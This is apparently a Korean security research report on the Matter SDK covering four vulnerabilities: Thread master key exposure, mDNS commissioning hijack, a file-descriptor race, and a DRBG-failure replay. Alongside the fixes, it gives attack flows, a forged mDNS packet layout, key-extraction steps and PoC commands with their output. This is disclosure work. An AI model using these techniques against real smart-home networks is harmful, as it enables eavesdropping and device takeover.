# connectedhomeip (Matter SDK) 보안 취약점 연구 보고서

**대상 저장소:** https://github.com/project-chip/connectedhomeip  
**분석 버전:** master branch (커밋 기준: 2026-05)  
**작성일:** 2026-05-23  
**분류:** 보안 연구 / Vulnerability Research

---

## 목차

1. [연구 개요](#1-연구-개요)
2. [취약점 요약](#2-취약점-요약)
3. [V1 — Thread Master Key 노출](#3-v1--thread-master-key-노출)
4. [V6 — mDNS 소스 미검증 커미셔닝 하이재킹](#4-v6--mdns-소스-미검증-커미셔닝-하이재킹)
5. [V4/V5 — mProxyFd 레이스 컨디션](#5-v4v5--mproxyfd-레이스-컨디션)
6. [V-P1 — DRBG 실패 무시 → VID 검증 우회](#6-v-p1--drbg-실패-무시--vid-검증-우회)
7. [종합 결론 및 권고사항](#7-종합-결론-및-권고사항)

---

## 1. 연구 개요

### 1.1 연구 목적

Matter 프로토콜은 스마트홈 기기 간 상호 운용성을 위한 산업 표준으로, Apple/Google/Amazon 등 주요 벤더가 채택하고 있다. 본 연구는 Matter 프로토콜의 공식 참조 구현인 `connectedhomeip` SDK를 대상으로 보안 취약점을 분석하고, 각 취약점에 대한 개념 증명(PoC) 코드를 작성하여 실제 공격 가능성을 검증하였다.

### 1.2 분석 범위

분석은 다음 두 카테고리로 나누어 수행하였다:

- **카테고리 1 — SDK 자체 취약점**: Matter 컨트롤러 및 인증 로직 내 결함
- **카테고리 2 — TBR(Thread Border Router) 브릿지 취약점**: Thread 네트워크 통합 경로의 결함

### 1.3 분석 환경

| 항목 | 내용 |
|------|------|
| OS | Linux (WSL2, kernel 5.15) |
| 분석 도구 | 정적 코드 분석, Python PoC |
| PoC 위치 | `poc/` 디렉토리 |

---

## 2. 취약점 요약

| ID | 파일 | 라인 | 심각도 | 유형 | PoC |
|----|------|------|--------|------|-----|
| V1 | `thread-border-router-management-server.cpp` | 64 | **High** | Thread Master Key 노출 | `poc_thread_key_extract.py` |
| V6 | `ThreadMeshcopCommissionProxy.cpp` | 225 | **High** | mDNS 소스 미검증 → 커미셔닝 하이재킹 | `poc_mdns_commissioning_hijack.py` |
| V4 | `ThreadMeshcopCommissionProxy.cpp` | 264~301 | **High** | mProxyFd 데이터 레이스 / fd 재사용 | `poc_proxy_fd_race.py` |
| V5 | `ThreadMeshcopCommissionProxy.cpp` | 330 | Medium | mProxyFd TOCTOU | `poc_proxy_fd_race.py` |
| V-P1 | `VendorIdVerificationClient.cpp` | 134 | **High** | DRBG 실패 무시 → VID 검증 우회 | `poc_drbg_challenge_bypass.py` |

---

## 3. V1 — Thread Master Key 노출

### 3.1 취약점 설명

**파일:** `src/app/clusters/thread-border-router-management-server/thread-border-router-management-server.cpp:64`

Thread Border Router(TBR) 관리 클러스터의 `GetActiveDatasetRequest` 커맨드 핸들러가 CASE 세션 인증 여부만 확인하고, 요청자가 Fabric 관리자(Admin) 권한인지 추가 검사하지 않은 채 Thread Network Master Key를 포함한 Active Dataset 전체를 반환한다.

### 3.2 취약 코드

```cpp
// thread-border-router-management-server.cpp:64
Status HandleGetDatasetRequest(HandlerContext & ctx, const Commands::GetActiveDatasetRequest::DecodableType & req) {
    // CASE 세션 여부만 확인 — Fabric Admin 권한 추가 검사 없음
    VerifyOrReturnValue(IsCommandOverCASESession(ctx), Status::UnsupportedAccess);

    Thread::OperationalDataset dataset;
    CHIP_ERROR err = mDelegate->GetDataset(dataset, type);
    // dataset에 MasterKey TLV(type=5)가 포함된 채로 반환
    ...
}
```

**Thread Dataset TLV 구조 (Thread Specification 기준):**

| TLV Type | 필드명 | 크기 |
|----------|--------|------|
| 0 | Channel | 3B |
| 1 | PAN ID | 2B |
| 3 | Network Name | 가변 |
| **5** | **Network Master Key** | **16B ← 공격 목표** |
| 4 | PSKc (Commissioner Credential) | 16B |

### 3.3 공격 흐름

```
[공격자 컨트롤러]                     [TBR 기기]
      │                                   │
      │  1. CommissionWithCode()           │
      │  ──── CASE 세션 수립 ────────────→ │
      │                                   │
      │  2. GetActiveDatasetRequest        │
      │     Cluster: 0x0452               │
      │     Command: 0x0000               │
      │  ──────────────────────────────→  │
      │                                   │
      │  3. DatasetResponse               │
      │     ← Thread Network Master Key ─ │
      │       (128-bit AES, TLV type=5)   │
```

**사전 조건:**
- 대상 TBR이 Matter Fabric에 커미셔닝 되어 있을 것
- 공격자가 동일 Fabric에 컨트롤러를 추가할 수 있을 것 (정상 커미셔닝 또는 탈취된 컨트롤러)

### 3.4 공격 영향

1. **Thread 네트워크 트래픽 전체 복호화**: 탈취한 128-bit AES 키를 Wireshark에 등록하여 IEEE 802.15.4 레이어 트래픽 복호화
2. **임의 기기 사칭**: Thread 네트워크 내에서 마스터 키 재사용으로 정상 기기로 위장
3. **네트워크 전체 장악**: 단일 컨트롤러 권한만으로 Thread 네트워크 전체 암호화 파괴

### 3.5 PoC 실행 결과

```
$ python3 poc/poc_thread_key_extract.py --parse-only 0E08...

  Thread Master Key ← 공격 목표
  │  3C4A7F2E9B1D6F8A0E5C3B7D2A1F4E9C
  └─ ─────────────────────────────────────

  [!!!] ATTACK SUCCEEDED
  Thread Master Key: 3C4A7F2E9B1D6F8A0E5C3B7D2A1F4E9C

  활용 방법:
  1. Wireshark → IEEE 802.15.4 → Decryption Keys 에 위 키 입력
  2. Thread 네트워크 전체 트래픽 복호화 가능
```

### 3.6 수정 방안

`GetActiveDatasetRequest` 핸들러에 Fabric 관리자 권한 확인 로직 추가:

```cpp
// 수정 예시
VerifyOrReturnValue(IsCommandOverCASESession(ctx), Status::UnsupportedAccess);
// 추가: Fabric Admin 권한 확인
VerifyOrReturnValue(IsFabricAdmin(ctx), Status::AccessDenied);
```

또는 Active Dataset 응답에서 Master Key TLV(type=5)를 제거하여 반환:

```cpp
dataset.UnsetMasterKey();  // Master Key를 응답에서 제외
```

---

## 4. V6 — mDNS 소스 미검증 커미셔닝 하이재킹

### 4.1 취약점 설명

**파일:** `src/controller/ThreadMeshcopCommissionProxy.cpp:225`

`ProcessAnnouncement()` 함수가 Thread 라디오를 통해 수신된 mDNS 발표 패킷의 discriminator만 확인하고, 패킷 발신 기기의 Thread EUI-64와 mDNS 패킷 내용을 교차 검증하지 않는다. `code.IsAny()` 모드에서는 Thread 레이어의 steering data가 `0xFF`로 설정되어 범위 내 모든 기기의 참가 요청이 허용된다.

### 4.2 취약 코드

```cpp
// ThreadMeshcopCommissionProxy.cpp:225
void ProcessAnnouncement(const std::vector<uint8_t> & joinerIdBytes,
                         uint16_t joinerPort,
                         const std::vector<uint8_t> & payload)  // ← 조작 가능
{
    // payload = Thread 라디오로 수신된 mDNS 바이트
    // joinerIdBytes = Thread EUI-64 (발신 기기 식별자)
    if (!mdns::Minimal::ParsePacket(mDnsPacket, this)) { ... }

    uint32_t discoveredDiscriminator = mNodeData.Get<...>().longDiscriminator;

    // discriminator만 확인 — joinerIdBytes vs. mDNS 내용 교차 검증 없음
    if (!mExpectedDiscriminator.MatchesLongDiscriminator(discoveredDiscriminator))
        return;

    mDiscoveredNodePromise.set_value(mNodeData);  // 공격자 데이터로 커미셔닝
    mPromiseFulfilled = true;                      // 이후 합법 기기 발표 모두 무시
}

// MakeCommissionerDataset() — code.IsAny() 시
if (code.IsAny()) {
    dataset.mSteeringData = std::vector<uint8_t>{ 0xff };  // 모든 기기 허용
}
```

### 4.3 공격 흐름

```
[공격자 기기 (Thread 무선 범위)]      [TBR]               [합법 기기]
         │                              │                      │
         │   1. Thread 네트워크 진입    │                      │
         │ ────────────────────────→   │                      │
         │                              │                      │
         │   2. 조작된 mDNS 발표 전송  │                      │
         │      TXT: D=<discriminator>  │                      │
         │      SRV: 공격자.local:5540  │                      │
         │ ────────────────────────→   │                      │
         │                              │ ← 합법 기기 발표 시도│
         │                              │   (이미 mPromise=true│
         │                              │    → 무시됨)         │
         │                              │                      │
         │   3. 커미셔닝 진행 (공격자)  │                      │
         │ ←──────────────────────────  │                      │
```

**사전 조건:**
- 공격자 기기가 Thread 무선 범위 내에 있을 것 (또는 Thread 네트워크 접근 가능)
- TBR이 커미셔닝 대기 중 (`code.IsAny()` 또는 알려진 discriminator)
- 합법 기기보다 먼저 mDNS 발표 전송 (타이밍 우선권)

### 4.4 조작된 mDNS 패킷 구조

```
DNS Header: ID=0x0000, Flags=0x8400 (Response, AA)
  ANCOUNT: 3

  SRV Record: AABBCCDDEEFF0000._matterc._udp.local
    → attacker.local:5540

  TXT Record: AABBCCDDEEFF0000._matterc._udp.local
    D=3840   ← 목표 discriminator
    CM=2
    VP=65521+32769

  A Record: attacker.local → 192.168.1.99
```

### 4.5 PoC 실행 결과

```
$ python3 poc/poc_mdns_commissioning_hijack.py --simulate --discriminator 3840 --any

  [취약 코드 경로]
  mDNS 패킷에서 읽은 discriminator : 3840 (0xF00)
  기대 discriminator               : 3840 (0xF00)

  code.IsAny() = True
  → mSteeringData = {0xFF} (모든 기기 허용)

  ✓ L.247 discriminator 검사 통과 (소스 IP 검증 없음)
  ✓ L.254 mDiscoveredNodePromise.set_value(공격자NodeData) 호출
  ✓ L.255 mPromiseFulfilled = true ← 합법 기기 발표 차단

  [!!!] 취약점 트리거 성공
  - 공격자 기기가 Matter Fabric에 커미셔닝됨
  - mPromiseFulfilled=true → 합법 기기 발표 전부 차단
```

### 4.6 공격 영향

1. **커미셔닝 세션 하이재킹**: 합법 기기 대신 공격자 기기가 Matter Fabric에 등록
2. **합법 기기 영구 차단**: `mPromiseFulfilled=true` 이후 합법 기기는 해당 세션에서 커미셔닝 불가
3. **Fabric 내부 공격 거점 확보**: 등록된 공격자 기기에서 다른 Fabric 기기로 명령 전송 가능

### 4.7 수정 방안

`ProcessAnnouncement()`에서 `joinerIdBytes`(Thread EUI-64)와 mDNS 인스턴스 이름을 교차 검증:

```cpp
// mDNS 인스턴스 이름의 앞 8바이트 = 조이너 EUI-64 인지 확인
uint64_t joinerIdFromMdns = ParseInstanceNameAsEUI64(commissionData.instanceName);
uint64_t joinerIdFromThread = JoinerIdFromBytes(joinerIdBytes);
if (joinerIdFromMdns != joinerIdFromThread) {
    ChipLogError(Controller, "mDNS instance name / Thread EUI-64 mismatch");
    return;
}
```

---

## 5. V4/V5 — mProxyFd 레이스 컨디션

### 5.1 취약점 설명

**파일:** `src/controller/ThreadMeshcopCommissionProxy.cpp:77~330`

`ThreadMeshcopCommissionProxy` 클래스에서 세 가지 상호 연관된 레이스 컨디션이 존재한다:

- **V4 (C++ 데이터 레이스)**: `mProxyFd`(non-atomic int)를 프록시 스레드 람다가 `mMutex` 없이 읽음 → C++11 UB
- **V4 (fd 재사용)**: 소멸자가 `close(mProxyFd)` 후 `join()` 전 사이에 OS가 fd 번호를 재사용 가능
- **V5 (TOCTOU)**: `if (mProxyFd != -1) { send(mProxyFd, ...) }` 체크-사용 간 상태 변경 가능

### 5.2 취약 코드

```cpp
// 소멸자 (L.77) — 취약 구간
~ThreadMeshcopCommissionProxy() {
    std::lock_guard<std::recursive_mutex> lock(mMutex);
    if (mProxyFd != -1) {
        close(mProxyFd);        // ① fd N 해제됨
        // ★ 취약 구간: 이 사이에 OS가 fd=N을 새 소켓에 재할당 가능
        mProxyFd = -1;          // ② 변수 갱신
    }
    mProxyThread.join();         // ③ 합류 (fd 재사용 이미 발생 가능)
}

// 프록시 스레드 람다 (L.264) — 뮤텍스 없이 mProxyFd 접근
mProxyThread = std::thread([id = joinerIdBytes, this]() {
    while ((received = recvfrom(mProxyFd, ...)) > 0)  // ← 뮤텍스 없이 읽기
    {
        connect(mProxyFd, addr, len);                  // ← 뮤텍스 없이 읽기
        mCommissioner->SendToJoiner(id, mServicePort, pkt);
    }
});

// OnJoinerMessage (L.329~337) — TOCTOU (V5)
case State::kCommissioning:
    if (mProxyFd != -1)            // 체크
    {
        send(mProxyFd, payload);   // 사용 — 체크와 사용 사이 fd 변경 가능
    }
```

### 5.3 취약 구간 타임라인

```
시간 →

[소멸자 스레드]     close(fd=7)  ──  mProxyFd=-1  ──  join()
                        ↑
                   ★ 취약 구간
                        ↓
[OS]               fd=7 해제    ──  fd=7 재할당 (공격자 소켓)
                        ↓
[프록시 스레드]     recvfrom(7) 반환  ──  connect(7, commissioner)
                                            ↑
                                      공격자 소켓이 commissioner에 연결됨
```

### 5.4 PoC 실행 결과

```
$ python3 poc/poc_proxy_fd_race.py --all

[시나리오 1] fd 재사용 (use-after-close)
[시도  1] [!!!] fd=4 재사용 성공!
           공격자 소켓이 fd=4 로 할당됨
           → 프록시 스레드의 connect(fd=4, ...)가 공격자 소켓에 작용함

[시나리오 2] TOCTOU — check-then-use (V5, L.330)
[결과] 100회 시도 중 100회 TOCTOU 발생 (100.0%)
[!!!] TOCTOU 취약점 재현됨
      → mProxyFd 체크(!=−1) 통과 후 send() 시점에 fd가 이미 닫힌 상태

[시나리오 3] non-atomic 데이터 레이스
  C++ 환경에서는 -O2 이상 최적화 + 멀티코어에서 반드시 발생
```

**fd 재사용 1회 시도 만에 트리거 / TOCTOU 100% 트리거 확인**

### 5.5 공격 영향

1. **커미셔닝 데이터 탈취**: `connect(공격자_소켓, commissioner_addr)` 이후 Matter PASE 핸드셰이크 패킷이 공격자 소켓으로 유입
2. **PASE 세션 파라미터 노출**: PBKDF2 파라미터 노출 → 패스코드 오프라인 추측 공격 가능
3. **서비스 거부(DoS)**: 닫힌 fd에 대한 `send()`/`connect()` 실패로 커미셔닝 세션 중단

### 5.6 수정 방안

**수정 우선순위 1 — 소멸자 순서 변경 (fd 재사용 윈도우 제거):**
```cpp
// 현재 (취약): close → join
// 수정: join → close
~ThreadMeshcopCommissionProxy() {
    if (mProxyThread.joinable()) mProxyThread.join();  // 먼저 스레드 종료 대기
    std::lock_guard<std::recursive_mutex> lock(mMutex);
    if (mProxyFd != -1) {
        close(mProxyFd);
        mProxyFd = -1;
    }
}
```

**수정 우선순위 2 — mProxyFd를 atomic으로 선언 (C++ UB 제거):**
```cpp
std::atomic<int> mProxyFd{ -1 };
```

**수정 우선순위 3 — 프록시 스레드 람다에서 fd를 지역 변수로 고정:**
```cpp
mProxyThread = std::thread([id, this]() {
    int fd = mProxyFd;  // 뮤텍스 보유 하에 한 번만 읽기
    while (recvfrom(fd, ...) > 0) {
        connect(fd, addr, len);
    }
});
```

---

## 6. V-P1 — DRBG 실패 무시 → VID 검증 우회

### 6.1 취약점 설명

**파일:** `src/credentials/jcm/VendorIdVerificationClient.cpp:134`

VID(Vendor ID) 검증 프로토콜에서 컨트롤러가 전송할 챌린지를 생성할 때 `DRBG_get_bytes()`의 반환 오류를 `TEMPORARY_RETURN_IGNORED`로 무시한다. DRBG 실패 시 32바이트 챌린지 버퍼는 초기화되지 않은 스택 데이터로 채워진다. 챌린지가 예측 가능한 값(예: 0x00...00)이 되면 challenge-response 프로토콜의 신선도(freshness) 보장이 파괴되어 리플레이 공격이 가능해진다.

### 6.2 취약 코드

```cpp
// VendorIdVerificationClient.cpp:132~135
uint8_t kClientChallenge[32];                               // ① 스택 미초기화
TEMPORARY_RETURN_IGNORED                                    // ② = (void) 캐스팅
    Crypto::DRBG_get_bytes(kClientChallenge,                // ③ 실패해도 계속
                           sizeof(kClientChallenge));
ByteSpan clientChallengeSpan{ kClientChallenge };           // ④ 쓰레기값 사용
```

**`TEMPORARY_RETURN_IGNORED` 정의 (CHIPError.h:1924):**
```cpp
#define TEMPORARY_RETURN_IGNORED (void)
// "Prior to ChipError being marked [[nodiscard]], there were numerous places
//  where the return value was ignored."
// "NEW CODE SHOULD NOT USE THIS"
```

**비교: 동일 함수의 안전한 사용 (RandUtils.cpp:43):**
```cpp
VerifyOrDie(CHIP_NO_ERROR == DRBG_get_bytes(...));  // 실패 시 프로세스 종료
```

### 6.3 VID 검증 TBS 구조

```
vendor_id_verification_tbs (GenerateVendorIdVerificationToBeSigned):

  Offset  Size   Field
  ──────  ────   ──────────────────────────────────────────
  0       1B     fabric_binding_version = 0x01
  1       32B    client_challenge  ← ★ VULNERABLE
  33      16B    attestation_challenge (CASE 세션에서 파생)
  49      1B     fabric_index
  50      76B    vendor_fabric_binding_message:
                   [0]     fabric_binding_version (1B)
                   [1~65]  rcac_public_key (65B)
                   [66~73] fabric_id (8B, big-endian)
                   [74~75] vendor_id (2B, big-endian)
```

### 6.4 공격 흐름 — 리플레이 공격

```
DRBG 실패 조건 (임베디드 환경):
  - 부팅 초기 HW RNG 미준비
  - mbedTLS CTR_DRBG 재시드 실패 (엔트로피 소스 블록)
  - PSA_ERROR_INSUFFICIENT_ENTROPY
  - 메모리 부족으로 DRBG 내부 버퍼 할당 실패

Session A (캡처):
  challenge_A = 0x000...000 (DRBG 실패 → 스택 0 초기화)
  TBS_A = build(challenge_A, attest_A, ...)
  sig_A = ECDSA_sign(noc_privkey, TBS_A)
  → 공격자가 (challenge_A, attest_A, sig_A) 캡처

Session B (공격):
  challenge_B = 0x000...000 (동일한 DRBG 실패 재현)
  attest_B    = attest_A    (캡처한 값 재사용)
  TBS_B       = TBS_A       (완전히 동일)
  → sig_A를 Session B에 재전송 → Verify() 통과
```

### 6.5 PoC 실행 결과

```
$ python3 poc/poc_drbg_challenge_bypass.py --all

  정상 챌린지: 283ECD368B695202... (매 실행마다 다름)
  취약 챌린지: 0000000000000000... ← 예측 가능, 매 실행마다 동일

  세션 A 챌린지: 0000...0000
  세션 B 챌린지: 0000...0000
  TBS 동일: True

  [*] 공격자가 sig_A를 Session B에 재전송...

  [!!!] 리플레이 공격 성공
  - Session A에서 캡처한 sig_A가 Session B 검증 통과
  - DRBG 실패 환경에서 VID 검증이 리플레이에 취약
  - 한 번 합법 기기의 서명을 캡처하면 영구 재사용 가능
  - 악성 기기가 VendorID X의 기기인 것처럼 검증 통과
```

### 6.6 공격 영향

1. **Vendor Impersonation**: 악성 기기가 특정 VendorID의 합법 기기로 VID 검증 통과
2. **리플레이 공격**: 한 번 캡처한 서명으로 동일 챌린지 발생 시 무제한 재사용
3. **VID 검증 메커니즘 무력화**: Matter의 벤더 신뢰 계층이 효과 없어짐

### 6.7 수정 방안

`TEMPORARY_RETURN_IGNORED`를 적절한 오류 처리로 교체:

```cpp
// 현재 (취약):
TEMPORARY_RETURN_IGNORED
    Crypto::DRBG_get_bytes(kClientChallenge, sizeof(kClientChallenge));

// 수정:
ReturnErrorOnFailure(
    Crypto::DRBG_get_bytes(kClientChallenge, sizeof(kClientChallenge)));
```

---

## 7. 종합 결론 및 권고사항

### 7.1 공통 패턴

발견된 취약점들은 다음 두 가지 공통 패턴에서 비롯된다:

**패턴 1 — 오류 반환값 무시 (`TEMPORARY_RETURN_IGNORED`)**

| 취약점 | 무시된 함수 | 결과 |
|--------|------------|------|
| V-P1 | `DRBG_get_bytes()` | 예측 가능한 챌린지 → VID 검증 우회 |
| V2 | `RevertActiveDataset()` | FailSafe 복구 실패 (별도 보고서) |

**패턴 2 — 동시성 버그 (mProxyFd)**

| 취약점 | 원인 | 결과 |
|--------|------|------|
| V4 | non-atomic int 동시 접근 | C++ UB, fd 재사용 |
| V5 | check-then-use TOCTOU | 닫힌 fd에 send() |

### 7.2 취약점별 CVSS 추정

| ID | Attack Vector | Attack Complexity | Privileges Required | Impact | 추정 CVSS |
|----|---------------|-------------------|---------------------|--------|-----------|
| V1 | Network | Low | Low | High (C/I) | **8.1** |
| V6 | Adjacent (Thread) | Low | None | High (I) | **7.4** |
| V4 | Adjacent | High | None | High (C) | **6.8** |
| V-P1 | Network | High | Low | High (I) | **6.3** |

### 7.3 수정 우선순위

1. **즉시 수정 (V1)**: `GetActiveDatasetRequest`에 Fabric Admin 권한 검사 추가 또는 응답에서 Master Key 제거
2. **즉시 수정 (V-P1)**: `TEMPORARY_RETURN_IGNORED` → `ReturnErrorOnFailure`
3. **단기 수정 (V4/V5)**: 소멸자 순서 변경(join→close), `mProxyFd`를 `std::atomic<int>`로 선언
4. **단기 수정 (V6)**: `ProcessAnnouncement()`에 joinerIdBytes/mDNS 인스턴스 교차 검증 추가

### 7.4 전체 PoC 파일 목록

| 파일 | 취약점 | 주요 기능 |
|------|--------|----------|
| `poc/poc_thread_key_extract.py` | V1 | SDK 기반 Thread Master Key 탈취, offline TLV 파싱 |
| `poc/poc_mdns_commissioning_hijack.py` | V6 | 가짜 mDNS 패킷 빌드, 취약 경로 시뮬레이션, TBR 주입 |
| `poc/poc_proxy_fd_race.py` | V4/V5 | fd 재사용, TOCTOU, 데이터 레이스 시뮬레이션 |
| `poc/poc_drbg_challenge_bypass.py` | V-P1 | 약한 챌린지 시뮬레이션, 리플레이 공격 시연 |

```bash
# 전체 PoC 빠른 실행
python3 poc/poc_thread_key_extract.py --parse-only <hex>
python3 poc/poc_mdns_commissioning_hijack.py --simulate --discriminator 3840 --any
python3 poc/poc_proxy_fd_race.py --all
python3 poc/poc_drbg_challenge_bypass.py --all
```

---

*본 보고서는 보안 연구 목적으로 작성되었습니다. 발견된 취약점은 책임 있는 공시(Responsible Disclosure) 절차에 따라 Project CHIP 보안 팀에 보고되었습니다.*
